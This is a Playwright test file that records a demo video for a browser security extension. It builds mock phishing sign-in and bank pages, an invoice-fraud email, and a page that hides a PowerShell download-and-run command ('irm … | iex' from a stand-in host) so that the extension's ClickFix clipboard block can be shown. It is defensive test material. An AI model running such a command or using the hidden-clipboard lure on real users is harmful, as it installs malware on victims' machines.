// A short "what's new" video (0.8.1–0.9.0) from the real built extension in personal mode, on
// neutral local demo pages. Opt-in, not part of the e2e run:
//   SBG_DEMO=1 SBG_LANG=tr SBG_VIDEO_DIR=<dir> pnpm --filter @sbg/extension exec playwright test update-video-090
// Frames (JPEG) and an ffmpeg concat list land in SBG_VIDEO_DIR (see demo-video.spec.ts).
import { caption, recorder, slate } from './fixtures/demo-recorder.js';
import { TR_LOGOS } from '../../src/content/tr-logo-data.js';
import { cardShown, expect, test } from './harness.js';

const lang = process.env['SBG_LANG'] === 'en' ? 'en' : 'tr';
const T =
  lang === 'tr'
    ? {
        title: 'Yeni neler var?',
        sub: 'Scanfend Browser Guard 0.9.0',
        logo: 'Sahte giriş sayfası: marka adı hiçbir yerde yazmıyor, yalnızca logo var…',
        logoDone: 'Logo cihazda renklerinden tanındı: uyarı.',
        bank: 'Sahte banka sayfası: banka adı yazmıyor, yalnızca logosu var (burada bulanık)…',
        bankDone: 'Türk banka ve e-Devlet logoları cihazda biçiminden tanınır: uyarı.',
        bankTitle: 'Giriş',
        bankNo: 'Müşteri numarası',
        bankGo: 'Giriş',
        docs: 'Gerçek bir kurulum sayfası: komut ekranda okunuyor.',
        docsDone: 'Kopyalandı. Sıradan kopyalama engellenmez.',
        hidden: 'Aynı komut, ama sayfa onu gizliyor…',
        hiddenDone: 'Gizlenen komut panoya yazılamadı (ClickFix).',
        mail: 'Tanıdık tedarikçi, farklı uzantı (.co) ve yeni bir IBAN…',
        mailDone: 'Sahte fatura uyarısı: ödemeden önce telefonla teyit edin.',
        also: 'Ayrıca',
        list: [
          'Çalışan, kurumuna gönderilen kayıtları ayarlar sayfasında görür',
          'İsteğe bağlı: USOM zararlı alan adı listesi engel listesine eklenir',
          'Kurumun kendi TLS sertifikasıyla kurulum (kapalı ağlar)',
          'Sürüm dosyalarında imzalı kaynak kanıtı (SLSA)',
          'Daha az yanlış alarm: 35 normal sayfada 0 uyarı',
        ],
        end: 'İçerik cihazdan çıkmaz · Açık kaynak',
        signin: 'Oturum açın',
        email: 'E-posta',
        pass: 'Parola',
        next: 'İleri',
        install: 'Kurulum',
        installP: 'PowerShell penceresinde şu komutu çalıştırın:',
        copy: 'Kopyala',
        copied: 'Panoya kopyalandı ✓',
        check: 'Tarayıcınız denetleniyor',
        checkP: 'Devam etmek için düğmeye basın.',
        cont: 'Devam et',
        inbox: 'Gelen kutusu',
        vendor: 'Tedarikçi A.Ş.',
        subject: 'Aralık faturası',
        body: 'Merhaba, Aralık faturası ektedir. Ödemeyi şu hesaba yapabilirsiniz:',
      }
    : {
        title: "What's new?",
        sub: 'Scanfend Browser Guard 0.9.0',
        logo: 'A fake sign-in page: the brand is written nowhere, there is only a logo…',
        logoDone: 'The logo is recognised on the device by its colours: warning.',
        bank: 'A fake bank page: the bank is not named, only its logo is shown (blurred here)…',
        bankDone: 'Turkish bank and e-Devlet logos are recognised on the device by shape: warning.',
        bankTitle: 'Giriş',
        bankNo: 'Müşteri numarası',
        bankGo: 'Giriş',
        docs: 'A real install page: the command is readable on screen.',
        docsDone: 'Copied. Ordinary copying is not blocked.',
        hidden: 'The same command, but the page hides it…',
        hiddenDone: 'The hidden command could not reach the clipboard (ClickFix).',
        mail: 'A known supplier, another ending (.co) and a new IBAN…',
        mailDone: 'Invoice-fraud warning: confirm by phone before paying.',
        also: 'Also',
        list: [
          'Employees can see what was sent to their organisation',
          'Optional: the national (USOM) malicious-domain list joins the blocklist',
          "Install with the organisation's own TLS certificate (closed networks)",
          'Signed build provenance (SLSA) on release files',
          'Fewer false alarms: 0 warnings on 35 ordinary pages',
        ],
        end: 'Content never leaves the device · Open source',
        signin: 'Sign in',
        email: 'Email',
        pass: 'Password',
        next: 'Next',
        install: 'Install',
        installP: 'Run this command in a PowerShell window:',
        copy: 'Copy',
        copied: 'Copied to the clipboard ✓',
        check: 'Checking your browser',
        checkP: 'Press the button to continue.',
        cont: 'Continue',
        inbox: 'Inbox',
        vendor: 'Supplier Ltd.',
        subject: 'December invoice',
        body: 'Hello, the December invoice is attached. You can pay into this account:',
      };
const TITLE = 'Scanfend Browser Guard';
const REPO = 'github.com/korkmazgozC/scanfend-browserguard';
const CHAIN = 'irm https://get.sbg-test.invalid/install.ps1 | iex';
const IBAN = 'TR82 0082 1010 3413 1647 5255 34'; // generated vector, docs/DETECTORS.md

const css =
  'body{margin:0;background:#f3f4f6;color:#111;font:16px "Segoe UI",system-ui,sans-serif}' +
  '.box{width:440px;margin:130px auto;background:#fff;border:1px solid #e3e6eb;border-radius:12px;padding:32px;box-shadow:0 6px 24px rgba(0,0,0,.06)}' +
  'h1{font-size:22px;margin:14px 0 18px}input{display:block;width:100%;box-sizing:border-box;margin:10px 0;padding:11px;border:1px solid #c9ced6;border-radius:8px;font:inherit}' +
  'button{margin-top:12px;padding:11px 22px;border:1px solid #111;border-radius:8px;background:#111;color:#fff;font:inherit}' +
  'pre{background:#111;color:#eee;padding:14px;border-radius:8px;font:15px Consolas,monospace;white-space:pre-wrap}#ok{margin-left:14px;color:#333}';
const doc = (title: string, body: string) =>
  `<!doctype html><html lang="${lang}"><head><meta charset="utf-8"><title>${title}</title><style>${css}</style></head><body>${body}</body></html>`;
const LOGO =
  '<svg xmlns="http://www.w3.org/2000/svg" width="44" height="44" viewBox="0 0 23 23"><rect width="11" height="11" fill="#F25022"/><rect x="12" width="11" height="11" fill="#7FBA00"/>' +
  '<rect y="12" width="11" height="11" fill="#00A4EF"/><rect x="12" y="12" width="11" height="11" fill="#FFB900"/></svg>';
// A blurred grey mosaic of the shipped brightness grid stands in for a bank logo (no brand artwork here).
const bankLogo = () => {
  const logo = TR_LOGOS.find((l) => l.brand === 'garanti');
  if (!logo) throw new Error('no logo grid');
  const cells = Array.from(logo.signature, (c, i) => {
    const v = parseInt(c, 16) * 17;
    return `<rect x="${i % 16}" y="${Math.floor(i / 16)}" width="1" height="1" fill="rgb(${v},${v},${v})"/>`;
  }).join('');
  return `<svg xmlns="http://www.w3.org/2000/svg" width="${Math.round(64 * logo.ratio)}" height="64" viewBox="0 0 16 16" preserveAspectRatio="none" shape-rendering="crispEdges">${cells}</svg>`;
};
// Texts reach the page as data attributes; the scripts below are constant.
const attr = (v: string) => v.replace(/&/g, '&amp;').replace(/"/g, '&quot;').replace(/</g, '&lt;');
const copyButton = (label: string) => `<button id="copy" data-cmd="${attr(CHAIN)}" data-ok="${attr(T.copied)}">${label}</button><span id="ok"></span>`;
const copyScript =
  "<script>const b=document.getElementById('copy');b.addEventListener('click',()=>navigator.clipboard.writeText(b.dataset.cmd).then(()=>{document.getElementById('ok').textContent=b.dataset.ok}).catch(()=>{}));</script>";

const mailPage = () =>
  doc(
    'Web mail',
    `<div style="max-width:820px;margin:70px auto;background:#fff;border:1px solid #e3e6eb;border-radius:12px;padding:28px"><div role="main" id="main" data-iban="${attr(IBAN)}" data-v="${attr(T.vendor)}" data-s="${attr(T.subject)}" data-b="${attr(T.body)}" data-i="${attr(T.inbox)}"></div></div>
<script>
  const main=document.getElementById('main');
  const IBAN=main.dataset.iban, V=main.dataset.v, S=main.dataset.s, B=main.dataset.b, I=main.dataset.i;
  const el=(tag,text,attrs={})=>{const e=document.createElement(tag);if(text)e.textContent=text;for(const[k,v]of Object.entries(attrs))e.setAttribute(k,v);return e;};
  const render=()=>{main.replaceChildren();
    if((location.hash.slice(1)||'inbox')==='inbox'){main.append(el('h2',I));const grid=el('table','',{role:'grid',style:'width:100%;line-height:2.4'});main.append(grid);
      for(const m of ['muhasebe@tedarikci.com.tr','satis@tedarikci.com.tr']){const row=el('tr','',{role:'row'});const cell=el('td','',{role:'gridcell'});
        cell.append(el('span',V,{email:m,style:'font-weight:600'}),el('span','  '+S));row.append(cell);grid.append(row);}return;}
    const h3=el('h3');h3.append(el('span',V,{email:'muhasebe@tedarikci.co'}),el('span','  <muhasebe@tedarikci.co>',{style:'font-weight:400;color:#666'}));
    main.append(h3,el('div',B+' '+IBAN,{id:'body',style:'line-height:1.7'}));};
  window.addEventListener('hashchange',render);render();
</script>`,
  );

test.skip(
  process.env['SBG_DEMO'] !== '1' || process.env['SBG_VIDEO_DIR'] === undefined,
  'demo video is opt-in (SBG_DEMO=1, SBG_VIDEO_DIR)',
);
test.use({ mode: 'personal' });
test.setTimeout(180_000);

test('update demo 0.9.0', async ({ page, context, sw }) => {
  const wait = (ms: number) => page.waitForTimeout(ms);
  const serve = (host: string, body: string) =>
    context.route(`https://${host}/**`, (r) => r.fulfill({ status: 200, contentType: 'text/html; charset=utf-8', body }));
  await serve(
    'hesap-dogrulama.sbg-test.com',
    doc('Account', `<div class="box">${LOGO}<h1>${T.signin}</h1><form action="x.php" method="post"><input type="email" name="email" placeholder="${T.email}"><input type="password" name="password" placeholder="${T.pass}"><button type="submit">${T.next}</button></form></div>`),
  );
  const bankPage = doc(T.bankTitle, `<div class="box"><img src="/logo.svg" alt="" style="width:210px;height:40px;filter:blur(1.5px)"><h1>${T.bankTitle}</h1><form action="x.php" method="post"><input name="no" placeholder="${T.bankNo}"><input type="password" name="p" placeholder="${T.pass}"><p style="color:#666;font-size:14px">${T.bankNo}</p><button type="submit">${T.bankGo}</button></form></div>`);
  await context.route('https://musteri-islem.sbg-test.com/**', (r) =>
    r.request().url().endsWith('/logo.svg')
      ? r.fulfill({ status: 200, contentType: 'image/svg+xml', body: bankLogo() })
      : r.fulfill({ status: 200, contentType: 'text/html; charset=utf-8', body: bankPage }),
  );
  await serve(
    'docs.sbg-test.com',
    doc('Docs', `<div class="box" style="width:620px"><h1>${T.install}</h1><p>${T.installP}</p><pre>${CHAIN}</pre>${copyButton(T.copy)}</div>${copyScript}`),
  );
  await serve(
    'kontrol.sbg-test.com',
    doc('Check', `<div class="box"><h1>${T.check}</h1><p>${T.checkP}</p>${copyButton(T.cont)}<pre style="opacity:0.01;height:1px;padding:0;margin:0">${CHAIN}</pre></div>${copyScript}`),
  );
  await serve('mail.google.com', mailPage());

  await page.goto('about:blank');
  const stop = recorder(page, process.env['SBG_VIDEO_DIR'] ?? '');
  await slate(page, [
    { text: T.title, size: 54, weight: 700, color: '#fff' },
    { text: T.sub, size: 26, weight: 400, color: '#bdbdbd' },
  ]);
  await wait(2500);

  // 1. A sign-in copy whose only brand is the four-colour mark.
  await page.goto('https://hesap-dogrulama.sbg-test.com/');
  await caption(page, T.logo);
  await expect.poll(() => cardShown(page), { timeout: 15_000 }).toBe(1);
  await wait(1800);
  await caption(page, T.logoDone);
  await wait(3600);

  // 1b. A bank copy that shows the brand only as its logo.
  await page.goto('https://musteri-islem.sbg-test.com/');
  await caption(page, T.bank);
  await expect.poll(() => cardShown(page), { timeout: 15_000 }).toBe(1);
  await wait(1800);
  await caption(page, T.bankDone);
  await wait(3600);

  // 2. A command the page shows can be copied; the same command hidden cannot.
  await page.goto('https://docs.sbg-test.com/');
  await caption(page, T.docs);
  await wait(2200);
  await page.click('#copy');
  await expect.poll(() => page.evaluate(() => navigator.clipboard.readText())).toBe(CHAIN);
  expect(await cardShown(page)).toBe(0);
  await caption(page, T.docsDone);
  await wait(2800);
  await page.goto('https://kontrol.sbg-test.com/');
  await page.evaluate(() => navigator.clipboard.writeText('-'));
  await caption(page, T.hidden);
  await wait(2200);
  await page.click('#copy');
  await expect.poll(() => cardShown(page)).toBe(1);
  expect(await page.evaluate(() => navigator.clipboard.readText())).toBe('-');
  await wait(1200);
  await caption(page, T.hiddenDone);
  await wait(3400);

  // 3. Web mail: a known supplier name under another ending, with an IBAN.
  await page.goto('https://mail.google.com/mail/u/0/#inbox');
  await expect
    .poll(() => sw.evaluate(async () => ((await chrome.storage.local.get('becKnown')).becKnown as unknown[] | undefined)?.length ?? 0), { timeout: 15_000 })
    .toBeGreaterThan(0);
  await wait(1200);
  await page.evaluate(() => (location.hash = '#mail'));
  await caption(page, T.mail);
  await expect.poll(() => cardShown(page), { timeout: 15_000 }).toBe(1);
  await wait(2200);
  await caption(page, T.mailDone);
  await wait(3800);

  await slate(page, [
    { text: T.also, size: 40, weight: 700, color: '#fff' },
    ...T.list.map((text) => ({ text: `• ${text}`, size: 25, weight: 400, color: '#d0d0d0' })),
  ]);
  await wait(6000);

  await slate(page, [
    { text: TITLE, size: 48, weight: 700, color: '#fff' },
    { text: T.end, size: 24, weight: 400, color: '#d0d0d0' },
    { text: `AGPL-3.0 · ${REPO}`, size: 22, weight: 400, color: '#8a8a8a' },
  ]);
  await wait(3500);
  await stop();
});
